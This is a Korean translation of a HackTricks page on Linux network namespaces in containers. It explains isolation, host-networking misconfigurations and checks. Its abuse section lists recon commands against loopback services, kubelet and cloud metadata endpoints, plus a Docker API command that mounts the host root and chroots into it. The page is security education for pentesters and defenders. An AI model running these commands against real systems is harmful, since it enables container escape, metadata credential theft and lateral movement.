# <span class="translation-source-anchor" id="network-namespace"></span>네트워크 네임스페이스

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

네트워크 네임스페이스는 네트워크 인터페이스, IP 주소, 라우팅 테이블, ARP/이웃 상태, 방화벽 규칙, 소켓, UNIX 도메인 추상 소켓 네임스페이스, `/proc/net` 같은 파일의 내용도 격리합니다.<sup>[[2]](#references)</sup> 이 때문에 컨테이너는 호스트의 실제 네트워크 스택을 소유하지 않고도 자체 `eth0`, 자체 로컬 경로, 자체 루프백 장치를 가진 것처럼 보일 수 있습니다.

보안 측면에서 이는 네트워크 격리가 단순히 포트 바인딩 이상의 문제이기 때문에 중요합니다. 전용 네트워크 네임스페이스는 워크로드가 직접 관찰하거나 재구성할 수 있는 범위를 제한합니다. 해당 네임스페이스를 호스트와 공유하면 컨테이너가 호스트의 수신 대기 소켓, 호스트 로컬 서비스, 추상 AF_UNIX 엔드포인트, 그리고 애플리케이션에 노출할 의도가 없었던 네트워크 제어 지점까지 갑자기 볼 수 있게 될 수 있습니다.

## <span class="translation-source-anchor" id="operation"></span>작동 방식

새로 생성된 네트워크 네임스페이스는 인터페이스가 연결될 때까지 비어 있거나 거의 비어 있는 네트워크 환경에서 시작합니다. 그런 다음 컨테이너 런타임은 가상 인터페이스를 생성하거나 연결하고, 주소를 할당하며, 경로를 구성해 워크로드에 기대한 연결성을 제공합니다. 브리지 기반 배포에서는 일반적으로 컨테이너가 호스트 브리지에 연결된 veth 기반 인터페이스를 보게 됩니다. Kubernetes에서는 CNI 플러그인이 Pod 네트워킹에 해당하는 설정을 처리합니다.

이 아키텍처를 보면 `--network=host` 또는 `hostNetwork: true`가 왜 그토록 큰 변화를 일으키는지 알 수 있습니다. 미리 준비된 전용 네트워크 스택을 받는 대신, 워크로드가 호스트의 실제 네트워크 스택에 합류합니다.

## <span class="translation-source-anchor" id="lab"></span>실습

거의 비어 있는 네트워크 네임스페이스는 다음과 같이 확인할 수 있습니다:

```bash
sudo unshare --net --fork bash
ip addr
ip route
```

일반 컨테이너와 호스트 네트워크를 사용하는 컨테이너를 다음과 같이 비교할 수 있습니다:

```bash
docker run --rm debian:stable-slim sh -c 'ip addr || ifconfig'
docker run --rm --network=host debian:stable-slim sh -c 'ss -lntp | head'
```

호스트 네트워크를 사용하는 컨테이너에는 더 이상 격리된 자체 소켓 및 인터페이스 관점이 없습니다. 이 변화만으로도 프로세스가 어떤 권한을 갖는지 따져 보기 전부터 이미 상당한 차이가 생깁니다.

## <span class="translation-source-anchor" id="runtime-usage"></span>런타임 사용

Docker와 Podman은 별도로 설정하지 않는 한 일반적으로 컨테이너마다 전용 네트워크 네임스페이스를 생성합니다. Kubernetes는 보통 각 Pod에 자체 네트워크 네임스페이스를 부여합니다. 이 네임스페이스는 해당 Pod 내부의 컨테이너끼리는 공유하지만 호스트와는 분리됩니다. 즉, `127.0.0.1`은 일반적으로 컨테이너 단위가 아니라 Pod 단위로 동작합니다. 한 컨테이너에서 localhost에만 바인딩된 수신 대기 소켓은 보통 같은 Pod의 사이드카 및 다른 컨테이너에서도 연결할 수 있습니다. Incus/LXC 시스템도 네트워크 네임스페이스 기반의 폭넓은 격리를 제공하며, 가상 네트워킹 구성의 종류가 더 다양한 경우가 많습니다.

공통 원칙은 전용 네트워킹이 기본 격리 경계이고, 호스트 네트워킹은 그 경계를 명시적으로 해제하는 선택이라는 것입니다.

## <span class="translation-source-anchor" id="misconfigurations"></span>잘못된 구성

가장 중요한 잘못된 설정은 단순히 호스트 네트워크 네임스페이스를 공유하는 것입니다. 성능, 저수준 모니터링 또는 편의를 위해 이렇게 설정하는 경우도 있지만, 컨테이너에 적용할 수 있는 가장 명확한 격리 경계 중 하나가 사라집니다. 호스트 로컬 리스너에 더 직접적으로 접근할 수 있고, 로컬호스트 전용 서비스도 접근 가능해질 수 있으며, `CAP_NET_ADMIN` 또는 `CAP_NET_RAW`와 같은 기능은 이를 통해 허용되는 작업이 이제 호스트 자체의 네트워크 환경에 적용되므로 훨씬 더 위험해집니다.

또 다른 문제는 네트워크 네임스페이스가 비공개인데도 네트워크 관련 기능을 과도하게 부여하는 것입니다. 비공개 네임스페이스가 도움이 되기는 하지만, 원시 소켓이나 고급 네트워크 제어가 무해해지는 것은 아닙니다.

Kubernetes에서 `hostNetwork: true`를 설정하면 Pod 수준의 네트워크 세분화를 얼마나 신뢰할 수 있는지도 달라집니다. Kubernetes 문서에 따르면 많은 네트워크 플러그인은 `hostNetwork` Pod 트래픽을 `podSelector` / `namespaceSelector` 매칭 시 제대로 구별하지 못해 일반 노드 트래픽으로 취급합니다.<sup>[[1]](#references)</sup> 공격자 관점에서 보면, 이는 침해된 `hostNetwork` 워크로드를 오버레이 네트워크 워크로드와 같은 정책상의 제약을 여전히 받는 일반 Pod가 아니라 노드 수준의 네트워크 거점으로 간주해야 하는 경우가 많다는 뜻입니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

격리가 취약한 환경에서 공격자는 호스트의 리스닝 서비스를 살펴보고, 루프백에만 바인딩된 관리 엔드포인트에 접근하며, 정확한 권한과 환경에 따라 트래픽을 도청하거나 간섭할 수 있고, `CAP_NET_ADMIN`이 있으면 라우팅 및 방화벽 설정을 재구성할 수도 있습니다. 클러스터에서는 이로 인해 측면 이동과 컨트롤 플레인 정찰도 더 쉬워질 수 있습니다.

호스트 네트워킹이 의심되면, 먼저 보이는 인터페이스와 리스너가 격리된 컨테이너 네트워크가 아니라 호스트에 속하는지 확인하세요:

```bash
ip addr
ip route
ss -lntup | head -n 50
```

루프백 전용 서비스는 흔히 처음 발견할 만한 중요한 대상입니다:

```bash
ss -lntp | grep '127.0.0.1'
curl -s http://127.0.0.1:2375/version 2>/dev/null
curl -sk https://127.0.0.1:2376/version 2>/dev/null
```

추상 UNIX 소켓도 놓치기 쉬운 또 다른 대상입니다. TCP/UDP 리스너처럼 보이지 않고 `/run` 아래에 파일 시스템 경로로 존재하지 않을 수도 있지만, 네트워크 네임스페이스의 범위에 속하기 때문입니다. 따라서 호스트 네트워크를 사용하는 컨테이너는 컨테이너에 바인드 마운트된 적이 없는 호스트 전용 제어 채널에도 접근할 수 있습니다:

```bash
ss -xap 2>/dev/null | head -n 50
grep -a '@' /proc/net/unix 2>/dev/null | head -n 50
```

과거 사례로 `containerd-shim` 추상 소켓 노출 취약점이 있었지만, 구체적인 CVE보다 더 중요한 일반적인 교훈은 워크로드가 호스트 네트워크 네임스페이스에 합류하는 순간, 추상 AF_UNIX 서비스도 공격 표면의 일부가 된다는 것입니다.<sup>[[3]](#references)</sup> 해당 소켓이 런타임 관련 또는 관리용으로 보인다면 [런타임 API 및 데몬 노출](../../runtime-api-and-daemon-exposure.md) 항목을 살펴보세요.

네트워크 기능이 있으면 워크로드가 보이는 네트워크 스택을 살펴보거나 변경할 수 있는지 확인하세요:

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link show
```

최신 커널에서는 호스트 네트워킹과 `CAP_NET_ADMIN`이 결합될 경우 단순한 `iptables` / `nftables` 변경을 넘어 패킷 경로에도 접근할 수 있습니다. `tc` 큐잉 규율과 필터 역시 네임스페이스 범위에 속하므로, 호스트 네트워크 네임스페이스를 공유하면 컨테이너가 볼 수 있는 호스트 인터페이스에 적용됩니다. `CAP_BPF`도 있으면 TC 및 XDP 로더와 같은 네트워크 관련 eBPF 프로그램도 고려 대상이 됩니다:<sup>[[4]](#references)</sup>

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw|cap_bpf'
for i in $(ls /sys/class/net 2>/dev/null); do
  echo "== $i =="
  tc qdisc show dev "$i" 2>/dev/null
  tc filter show dev "$i" ingress 2>/dev/null
  tc filter show dev "$i" egress 2>/dev/null
done
bpftool net 2>/dev/null
```

공격자가 방화벽 규칙을 다시 쓰는 데 그치지 않고 호스트 인터페이스 수준에서 트래픽을 복제하거나, 리디렉션하거나, 형성하거나, 버릴 수 있기 때문에 이는 중요합니다. 비공개 네트워크 네임스페이스에서는 이러한 작업이 컨테이너의 뷰에 국한되지만, 공유 호스트 네임스페이스에서는 호스트에 영향을 미칩니다.

클러스터 또는 클라우드 환경에서 호스트 네트워킹은 메타데이터 및 컨트롤 플레인 인접 서비스에 대한 빠른 로컬 정찰을 수행할 이유가 되기도 합니다:

```bash
for u in \
  http://169.254.169.254/latest/meta-data/ \
  http://100.100.100.200/latest/meta-data/ \
  http://127.0.0.1:10250/pods; do
  curl -m 2 -s "$u" 2>/dev/null | head
done
```

Kubernetes에서는 여러 컨테이너가 있는 Pod에서 **어떤** 컨테이너든 침해되면 같은 네트워크 네임스페이스를 공유하는 형제 컨테이너 및 사이드카가 연 로컬호스트 리스너에도 접근할 수 있다는 점을 기억하세요. 서비스 메시, 관측성, 보조 컨테이너에서는 특히 중요합니다. 이러한 구성 요소의 관리 또는 디버그 인터페이스는 클러스터 전체가 아니라 의도적으로 Pod 내부에서만 접근할 수 있도록 설정되기 때문입니다:

```bash
ss -lntup | grep -E '127.0.0.1|::1'
curl -s http://127.0.0.1:15000/server_info 2>/dev/null | head
curl -s http://127.0.0.1:15000/config_dump 2>/dev/null | head
```

“localhost에 바인딩됨”은 **Pod 내부에서만 접근 가능**하다는 뜻이지, **컨테이너 내부에서만 접근 가능**하다는 뜻이 아닙니다. Pod의 컨테이너 하나가 침해되면 그런 가정은 더 이상 성립하지 않습니다.

### <span class="translation-source-anchor" id="full-example-host-networking--local-runtime--kubelet-access"></span>전체 예시: 호스트 네트워킹 + 로컬 런타임 / kubelet 접근

호스트 네트워킹이 자동으로 호스트 루트 권한을 제공하는 것은 아니지만, 노드 자체에서만 의도적으로 접근할 수 있는 서비스를 노출하는 경우가 많습니다. 이러한 서비스 중 하나라도 보호가 허술하면 호스트 네트워킹은 직접적인 권한 상승 경로가 됩니다.

localhost의 Docker API:

```bash
curl -s http://127.0.0.1:2375/version 2>/dev/null
docker -H tcp://127.0.0.1:2375 run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

localhost의 kubelet:

```bash
curl -k https://127.0.0.1:10250/pods 2>/dev/null | head
curl -k https://127.0.0.1:10250/runningpods/ 2>/dev/null | head
```

Impact:

- 로컬 런타임 API가 적절한 보호 없이 노출된 경우 호스트가 직접 침해될 수 있음
- kubelet 또는 로컬 에이전트에 접근할 수 있는 경우 클러스터 정찰 또는 측면 이동 가능
- `CAP_NET_ADMIN`과 결합하면 트래픽 조작 또는 서비스 거부가 가능함

## <span class="translation-source-anchor" id="checks"></span>점검

이러한 점검의 목적은 프로세스가 전용 네트워크 스택을 사용하는지, 어떤 경로와 리스너가 보이는지, 그리고 기능을 시험하기도 전에 네트워크 관점이 이미 호스트와 유사해 보이는지를 파악하는 것입니다.

```bash
readlink /proc/self/ns/net   # Current network namespace identifier
readlink /proc/1/ns/net      # Compare with PID 1 in the current container / pod
lsns -t net 2>/dev/null      # Reachable network namespaces from this view
ip netns identify $$ 2>/dev/null
ip addr                      # Visible interfaces and addresses
ip route                     # Routing table
ss -lntup                    # Listening TCP/UDP sockets with process info
ss -xap                      # UNIX sockets, including abstract namespace entries
grep -a '@' /proc/net/unix   # Quick view of abstract AF_UNIX sockets in this netns
```

여기서 주목할 점:

- `/proc/self/ns/net`과 `/proc/1/ns/net`이 이미 호스트와 유사해 보인다면, 컨테이너가 호스트 네트워크 네임스페이스나 다른 비전용 네임스페이스를 공유하고 있을 수 있습니다.
- 셸이 이미 이름이 지정된 네임스페이스나 영구 네임스페이스 내부에 있고, 호스트 측의 `/run/netns` 객체와 연결해 확인하려는 경우 `lsns -t net`과 `ip netns identify`가 유용합니다.
- `ss -lntup`은 루프백 전용 리스너와 로컬 관리 엔드포인트를 보여 주므로 특히 유용합니다. `ss -xap`과 `/proc/net/unix`는 일반적인 파일시스템 소켓 검색으로는 놓치는 추상 소켓의 정보를 더해 줍니다.
- `CAP_NET_ADMIN`, `CAP_NET_RAW` 또는 `CAP_BPF`가 있으면 경로, 인터페이스 이름, 방화벽 상태, `tc` 상태, eBPF 연결이 훨씬 더 중요해집니다.
- Kubernetes에서 `hostNetwork` Pod의 서비스 이름 확인이 실패하는 것은 서비스가 없어서가 아니라 Pod가 `dnsPolicy: ClusterFirstWithHostNet`을 사용하지 않기 때문일 수 있습니다.
- 여러 컨테이너가 있는 Pod에서는 localhost 리스너가 Pod 전체의 네트워크 네임스페이스에 속합니다. 따라서 루프백 전용 포트가 침해된 컨테이너에서 접근 불가능하다고 판단하기 전에 사이드카와 같은 Pod의 다른 컨테이너를 확인하세요.

컨테이너를 검토할 때는 항상 네트워크 네임스페이스와 기능 집합을 함께 평가하세요. 호스트 네트워킹과 강력한 네트워크 기능을 함께 사용하는 경우는 브리지 네트워킹과 제한된 기본 기능 집합을 사용하는 경우와 보안 상태가 크게 다릅니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Kubernetes NetworkPolicy 및 `hostNetwork` 관련 주의 사항](https://kubernetes.io/docs/concepts/services-networking/network-policies/)
- [2] [Linux `network_namespaces(7)`와 추상 UNIX 소켓 격리](https://man7.org/linux/man-pages/man7/network_namespaces.7.html)
- [3] [containerd 보안 권고: 호스트 네트워크 컨테이너에 노출되는 추상 Unix 도메인 소켓](https://github.com/containerd/containerd/security/advisories/GHSA-36xw-fx78-c5r4)
- [4] [네트워크 관련 eBPF 프로그램의 eBPF 토큰 및 기능 요구 사항](https://docs.ebpf.io/linux/concepts/token/)

{{#include ../../../../../banners/hacktricks-training.md}}
